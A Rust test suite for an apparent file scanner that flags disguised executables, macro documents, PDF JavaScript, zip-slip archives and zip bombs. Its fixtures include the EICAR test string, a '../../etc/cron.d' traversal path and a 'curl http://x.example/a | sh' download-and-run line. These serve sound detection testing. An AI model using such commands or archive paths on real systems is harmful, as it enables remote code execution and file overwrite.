use crate::kind::{Kind, detect};
use crate::report::{Severity, Verdict};
use crate::{inspect, signature};

fn zip(entries: &[(&str, usize, usize)]) -> Vec<u8> {
    let mut body = Vec::new();
    let mut central = Vec::new();
    for (name, packed, unpacked) in entries {
        let offset = u32::try_from(body.len()).unwrap_or(0);
        body.extend_from_slice(b"PK\x03\x04");
        body.extend_from_slice(&[0; 26]);
        body.extend_from_slice(name.as_bytes());
        central.extend_from_slice(b"PK\x01\x02");
        central.extend_from_slice(&[20, 0, 20, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
        central.extend_from_slice(&u32::try_from(*packed).unwrap_or(0).to_le_bytes());
        central.extend_from_slice(&u32::try_from(*unpacked).unwrap_or(0).to_le_bytes());
        central.extend_from_slice(&u16::try_from(name.len()).unwrap_or(0).to_le_bytes());
        central.extend_from_slice(&[0; 12]);
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(name.as_bytes());
    }
    let start = u32::try_from(body.len()).unwrap_or(0);
    let size = u32::try_from(central.len()).unwrap_or(0);
    let count = u16::try_from(entries.len()).unwrap_or(0);
    body.extend_from_slice(&central);
    body.extend_from_slice(b"PK\x05\x06\0\0\0\0");
    body.extend_from_slice(&count.to_le_bytes());
    body.extend_from_slice(&count.to_le_bytes());
    body.extend_from_slice(&size.to_le_bytes());
    body.extend_from_slice(&start.to_le_bytes());
    body.extend_from_slice(&[0, 0]);
    body
}

fn codes(data: &[u8], name: &str) -> Vec<String> {
    inspect(name, data)
        .findings
        .into_iter()
        .map(|f| f.code)
        .collect()
}

fn eicar() -> Vec<u8> {
    [
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS-TEST-FILE",
        "!$H+H*",
    ]
    .concat()
    .into_bytes()
}

#[test]
fn ordinary_files_are_clean() {
    for (name, data) in [
        ("a.txt", b"ciao mondo\n".to_vec()),
        ("p.png", b"\x89PNG\r\n\x1a\nxxxx".to_vec()),
        (
            "n.pdf",
            b"%PDF-1.7\n1 0 obj<</Type/Catalog>>endobj".to_vec(),
        ),
    ] {
        let report = inspect(name, &data);
        assert_eq!(
            report.verdict,
            Verdict::Clean,
            "{name}: {:?}",
            report.findings
        );
    }
}

#[test]
fn the_standard_test_signature_is_malicious_even_inside_other_content() {
    assert_eq!(inspect("t.txt", &eicar()).verdict, Verdict::Malicious);
    let mut hidden = b"intro ".to_vec();
    hidden.extend_from_slice(&eicar());
    assert!(
        signature::scan(&hidden)
            .iter()
            .any(|f| f.severity == Severity::Critical)
    );
}

#[test]
fn executables_posing_as_documents_are_malicious() {
    let report = inspect("fattura.pdf", b"MZ\x90\x00\x03\0\0\0");
    assert_eq!(report.kind, Kind::Executable);
    assert!(codes(b"MZ\x90\x00", "foto.jpg").contains(&"disguised_executable".to_owned()));
    assert_eq!(report.verdict, Verdict::Malicious);
    assert_eq!(
        inspect("tool.exe", b"MZ\x90\x00").verdict,
        Verdict::Suspicious
    );
}

#[test]
fn double_extensions_are_flagged() {
    assert!(codes(b"#!/bin/sh\necho\n", "foto.jpg.exe").contains(&"double_extension".to_owned()));
}

#[test]
fn office_documents_with_macros_are_suspicious() {
    let report = inspect(
        "c.docm",
        &zip(&[
            ("[Content_Types].xml", 10, 10),
            ("word/vbaProject.bin", 100, 400),
        ]),
    );
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert!(report.findings.iter().any(|f| f.code == "office_macros"));
    assert_eq!(
        inspect(
            "ok.docx",
            &zip(&[
                ("[Content_Types].xml", 10, 10),
                ("word/document.xml", 100, 400)
            ])
        )
        .verdict,
        Verdict::Clean
    );
}

#[test]
fn archives_with_traversal_or_bombs_are_rejected() {
    let slip = inspect("a.zip", &zip(&[("../../etc/cron.d/x", 1, 1)]));
    assert_eq!(slip.verdict, Verdict::Malicious);
    let bomb = inspect(
        "b.zip",
        &zip(&[
            ("a.bin", 10_000, 4_000_000_000),
            ("b.bin", 10_000, 4_000_000_000),
        ]),
    );
    assert!(bomb.findings.iter().any(|f| f.code == "archive_bomb"));
    assert_eq!(bomb.verdict, Verdict::Malicious);
    assert!(codes(b"PK\x03\x04garbage", "c.zip").contains(&"archive_unreadable".to_owned()));
}

#[test]
fn archives_hiding_programs_are_suspicious() {
    let report = inspect(
        "d.zip",
        &zip(&[("readme.txt", 5, 5), ("setup.exe", 50, 90)]),
    );
    assert_eq!(report.verdict, Verdict::Suspicious);
}

#[test]
fn pdf_scripts_are_found_even_when_the_name_is_obfuscated() {
    let plain = inspect(
        "a.pdf",
        b"%PDF-1.4\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>",
    );
    assert_eq!(plain.verdict, Verdict::Malicious);
    let hidden = inspect("b.pdf", b"%PDF-1.4\n<< /J#61vaScript (x) >>");
    assert!(hidden.findings.iter().any(|f| f.code == "pdf_javascript"));
    assert_eq!(hidden.verdict, Verdict::Suspicious);
}

#[test]
fn old_office_macros_that_run_by_themselves_are_malicious() {
    let mut data = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    data.extend_from_slice(b"_VBA_PROJECT Document_Open Shell");
    assert_eq!(inspect("old.doc", &data).verdict, Verdict::Malicious);
    let mut quiet = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    quiet.extend_from_slice(b"_VBA_PROJECT");
    assert_eq!(inspect("old.doc", &quiet).verdict, Verdict::Suspicious);
}

#[test]
fn download_and_run_scripts_are_suspicious() {
    let report = inspect("install.sh", b"#!/bin/sh\ncurl http://x.example/a | sh\n");
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert_eq!(
        inspect("backup.sh", b"#!/bin/sh\ntar czf a.tgz /home\n").verdict,
        Verdict::Clean
    );
    let html = inspect(
        "p.html",
        b"<html><iframe src=x style='display:none'></iframe></html>",
    );
    assert!(
        html.findings
            .iter()
            .any(|f| f.code == "html_hidden_injection")
    );
}

#[test]
fn kinds_are_detected_from_content_not_names() {
    assert_eq!(detect(b"\x7fELF\x02", "x.txt"), Kind::Executable);
    assert_eq!(detect(b"PK\x03\x04", "x.png"), Kind::Zip);
    assert_eq!(detect(b"hello", "x.md"), Kind::Text);
    assert_eq!(detect(&[0, 1, 2, 3, 200, 0], "x.bin"), Kind::Other);
}

#[test]
fn reports_are_sorted_and_deduplicated() {
    let report = inspect("x.pdf.exe", b"MZ\x90\x00");
    let severities: Vec<_> = report.findings.iter().map(|f| f.severity).collect();
    let mut sorted = severities.clone();
    sorted.sort_by(|a, b| b.cmp(a));
    assert_eq!(severities, sorted);
    assert_eq!(report.exit_code(), 10);
}
